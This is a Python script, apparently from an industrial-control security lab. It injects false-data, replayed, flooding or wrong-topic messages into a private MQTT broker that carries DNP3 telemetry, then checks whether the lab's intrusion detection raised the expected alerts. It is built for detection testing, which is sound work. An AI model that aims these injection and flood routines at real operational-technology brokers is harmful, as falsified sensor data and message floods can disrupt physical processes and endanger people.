"""Bounded injection into the private lab broker; no external target option."""
import argparse
import os
import json
import threading
import time
from uuid import uuid4
from datetime import datetime, timezone
from pathlib import Path
import paho.mqtt.client as mqtt
from .training_assets import ASSET_BY_ID, PRIMARY_ASSET, asset_id


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('--scenario', choices=['fdi', 'replay', 'flood', 'topic'], required=True)
    parser.add_argument('--asset', choices=tuple(ASSET_BY_ID), default=os.getenv('LAB_ASSET_ID', PRIMARY_ASSET))
    args = parser.parse_args()
    ready = threading.Event()
    snapshot = {}
    def on_message(client, userdata, packet):
        try:
            event = json.loads(packet.payload)
            if event.get('source') == 'dnp3-outstation' and asset_id(event) == args.asset and not event.get('attack_run_id'):
                snapshot.update(event)
                ready.set()
        except (ValueError, AttributeError):
            pass
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id='bounded-lab-attack-' + uuid4().hex[:8])
    client.on_connect = lambda c, u, f, r, p: c.subscribe('ot/lab/telemetry', qos=1)
    client.on_message = on_message
    client.connect('mosquitto', 1883, 30)
    client.loop_start()
    try:
        if not ready.wait(20):
            raise SystemExit('No live DNP3 telemetry observed; attack cancelled.')
        event = dict(snapshot)
        run_id = os.getenv('LAB_RUN_ID') or 'attack-' + args.scenario + '-' + uuid4().hex[:8]
        started_at = datetime.now(timezone.utc).isoformat()
        alert_path = Path('/var/log/ics-ids/alerts.jsonl')
        offset = alert_path.stat().st_size if alert_path.exists() else 0
        event['attack_run_id'] = run_id
        event['asset_id'] = args.asset
        event['trace_id'] = run_id
        if args.scenario == 'fdi':
            event['value'] = 125
        if args.scenario == 'replay':
            event['sequence'] = 0
        topic = '/control/lab-test' if args.scenario == 'topic' else 'ot/lab/telemetry'
        # Longer bounded observation window; ordinary polling remains active.
        count, delay = (500, .01) if args.scenario == 'flood' else (200, .1)
        print(json.dumps({'attack_run_id': run_id, 'scenario': args.scenario,
                          'messages': count, 'duration_seconds': round(count * delay), 'topic': topic}), flush=True)
        for _ in range(count):
            client.publish(topic, json.dumps(event), qos=1).wait_for_publish(timeout=3)
            time.sleep(delay)
        print('Injection ended; normal polling was left running and restores the live reading.', flush=True)
        time.sleep(3)
        expected = {'fdi': 'OT-RANGE-001', 'replay': 'OT-REPLAY-001',
                    'flood': 'OT-FLOOD-001', 'topic': 'SURICATA-9000020'}[args.scenario]
        findings = []
        if alert_path.exists():
            with alert_path.open('rb') as stream:
                stream.seek(offset)
                for line in stream:
                    try:
                        row = json.loads(line)
                        if row.get('evidence', {}).get('attack_run_id') == run_id or (args.scenario == 'topic' and row.get('rule_id') == expected):
                            findings.append(row)
                    except ValueError:
                        continue
        report = dict(run_id=run_id, scenario=args.scenario, asset_id=args.asset, started_at=started_at,
                      ended_at=datetime.now(timezone.utc).isoformat(), status='completed',
                      expected_rules=[expected], observed_rules=sorted({r['rule_id'] for r in findings}),
                      local_detection=any(r['rule_id'] == expected for r in findings),
                      correlation='attack_run_id (topic signature uses scenario time window)',
                      wazuh_indexed='unverified', findings=findings)
        folder = Path('/reports/live-runs')
        folder.mkdir(parents=True, exist_ok=True)
        (folder / (run_id + '.json')).write_text(json.dumps(report, indent=2), encoding='utf-8')
        print(json.dumps({key: value for key, value in report.items() if key != 'findings'}), flush=True)
    finally:
        client.disconnect()
        client.loop_stop()

if __name__ == '__main__':
    main()
